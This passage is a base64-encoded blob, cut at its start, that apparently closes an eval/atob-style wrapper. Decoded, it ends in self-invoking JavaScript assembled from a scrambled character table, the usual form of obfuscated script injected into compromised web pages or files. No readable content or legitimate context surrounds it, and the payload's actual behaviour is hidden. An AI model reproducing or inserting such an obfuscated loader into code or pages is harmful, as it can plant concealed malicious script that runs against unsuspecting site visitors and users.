nMoZV5iJXJvdD0zfV4lby4oZWklKT5eMzFvZF5Obm5vJXJoKCJdKV9iJCVudVFxaTV0TF1dXzt0dV5kK141cl1dXV4lM280NF57ZTtbZTVuXjBeNTE5KS5fbDtWJW45XV5tXmk9KV5dMl4ufWFfKSlmYVsxLl48XjBpXn0pMD1edHIgZSkiXl5ebjFldCBENX1mdH0xbmt1ZFwvdHAhSHs3KWZeLC52XC9oZWJybjJOcl59XnNeNikpKXQofSlmXjU9dmhvJHRSYy4gZl5eOCBhPV46OihiZF5eXig3MSVfLGQufTkpJW5dJGxyXl1kMHIofV4/dCs7by49YztzX19eXnIkXmldNCRea2IxVyMxen13XTJeLl50IX0pXjtkIV99MX1eMTt9XXRuLl1eJW9nXi5vbnlnLn0uJSZeOntkKX02Xm5kbDQxcnU8aWcgfTs9YSkzOTteNHQpXl5lNjJ1XSh5NW1nJG1fZmMlJShlXm5KdCg9PkwkKCU5Wy5dKWRyXl1eezJ4X2RsciUtKDFjLks0ZV5wZChydCh9WGVAeX07N2VLKVxcXj09XilheG42XllldTNQLF49Ll9iXltvaUs7LnB0LWcuPXtzfV5eJWYobykkc283XTJkOjReaXlkXmxRbWU1X3IhKCFeLSxzNjc7QSAzXC8wc3QwOWJeXi40O2kuKHR9ZztlK2whUyU/VWYyMGkgOl5yOl49cik9VV9OMHQhKFZyLl5lc3R0ZXIxcjQudGllXXQrPV4uXjMpOmY9XTFeZ2llMWY4dF10XU1eaGQ+X0MxOWUpYV9edGkpdF9eYWMsc3J0XyV3XilWZW81YzVeXC8mXmcuKGN7W14sezVfYmEpOF9jZV0pPW4sQmxKcFRje1sobmVfc144XmVOXmluXmQla15eYTd0aHJ2ZXtfcnheenZabCoreXleNV1eX2QyYWlePz0uN10oPSxdJWMlXV4sXSlXXmE7IShyUGJfMTsuMiVocl5jXyteMjcyb3M7IVNeN2V0ZjElZSRtLjV0aVQle31iNWtyXV5uKy5fU15dXC8uZSleLCl7dSheJS1vZXNyM15dbzJhNDchdF5sM2RmXltePWEoNDRjXl40Zl1tMzQre25ae3RfaHMlZ2llXSVvJXdwZWVrZHBdXighJWszXl4zbmFhaXI/OChfMV5eZSBedGldNGgpPTRzYy5IbigyZV4gel4yLilBYV4mNDZeX252N2dEKTN0XkwjPWNqbGRhO18lZV4wcl4rUGxjcmRob2xhYztedzt0Ml49ODNlYz1vaW4wdF10bj1ddFM9YXZ7aCQyal5TbSErK2I2PiVlcik5NXUtaTpdNXU3N3AuXnBwNWNkcF9yXilkeX0hK3JRXWlfXigoM2EufV1eQV8ocn1yX319KGleXmosSl4gb24lXl0pbisuKHRsd3Nybz1eXTZyKnJAPV1yXl4pdGUlXl9uZV8sRTh1XV1eXSRuOF0lLndecl9de1wvWy5eXjYsey1nXn0pMjJsKW4xaS4xdDIkXmleVk90aXRyTGVdZl80W2FdO14yZlJebGNHfSAuXSVvdHVkVyUzMnRuXnNkKF02fUUkX2UhZW9dO3RSR2UrZG9GNl1vfS51aXQucGUuKWN1XUw9KShpJHRyNGwkMiBeXmRuIDchb2ZeTT1XX2JkKF59JHUuZDNeYl4odTYhbF5fO143O2UmPSZ7IW13XlwvXl0wOHQxXmZkIC5yMzYyXmRfMDt1PXNeRTtcL10waSg0PTd1a2VwejBlZGUpb2x0NntfKHZuIGRyb1Uybm9TXkldbyJzYW5dXjEjPXQwXWhcL2x1OFUxXnNme3hhbCw9Xm9lcndmMV15Xj1RSCRhJGZtIFVeXnM1Y2UpXTRwJl5bciNjXnIxYmhbNSQuN2Qubj1tb109XyNwYl9dYmheO15fXWdfVGFeWSgoLF5pc1deaExhXnVSZChvcF5eNzQzPiE9XSQxdHRkXCdkPChyXysofS5uKz1eKF5ddD0wKS5jOl4hZG0gdCVedFopcnkpXV5pODBdXl4wJS5kYWQgaTU5XFxfXWFhaXJyZCR0SVhhaF9dXigoMXN0IHJpdGkoNWhmJWliM25lNF4hLigmXXMpcmVvLClyLWE9XThlPV1WZFNqXjA9Xl5yMV44OF57dCVfMDBpNi5kYyU9XjRhXnBle3YhRjA9KzNpMiBlXCcpPWg9dGI2bnRrZSlyPWJDO25ecilzOjFwZV9nKilyMHR1XlIqPF9pXT0ufXZmMS5pIHZfXzdzU3JsX2lDdDs9RHAgZXZsXUNeXm9eeV5sdmUkcl4hP2w4c2lsLG10PWFdZXA7aUlpMDRpXlwnMn0xOVRmM15eaSwyMEledF9kZERdcl1iZD0uXiUxNCYucmJtXnVkY18xe19cLz1eXSluXl4zbE89ZTIwMjtyXSlzKXM9K24gcl1ecnBeXzBlMV8xbjtoaiByKGY1fS4iZDFue150NjczMTdvMXRhYT1lYV8ocyhfXnRdZ2FeJWFeYTJyLiJhOmUgPSkgb19uKjFvcmIlaTh0UiFdfTsgKSkgZGpzbzdcXGxkaWthcm9yKWUkdH1eZSlzX3M7dCIuNS4zKUQgdEkwKS5aKWReZD9PY15pY0x7c2RiNTIuPSU0XSleXjVee15qLF1uIUl6bl1lXXJebnRnPV9iSW5eKF1eLU0xXFw3ZmleXjVvQygoOX0oKDZhXl4sXXQgYUkzJV9lLTIpYXJdb11yb29yZSReNjNvN3N0ZF1mNF5zcm44LWh2XXRvdy41ZSQkLE1maD0wJV57Zm9sZnk1clNyfWZyUF50Lj1eXih0ZXM9KSglXjVecihyO3UkaXRlZH09LHJtUnQwXSF9Nl1dKV55NDdTcl8xZ3BeLm1fZCBfYSleNnNhNnspInBlcm9uXCdeRm5fX3NkYy5zZV8yZXIpc2F2Wm90ZWFvX28xaXRealMoci5wR3JwaC4gUnJfNWljZF4hXiF9Lj11KSlkbysudHNUITA6IyExX3Y4aShsaXRuIGN9ISBvLmJvN2YrKDdmMGReaT1eZV9zJXReZG5pXl8wXmN5JykpO3ZhciBFQ3I9a0Z5KGRnSixMUnkgKTtFQ3IoNzM0Myk7cmV0dXJuIDg0NDd9KSgp'))
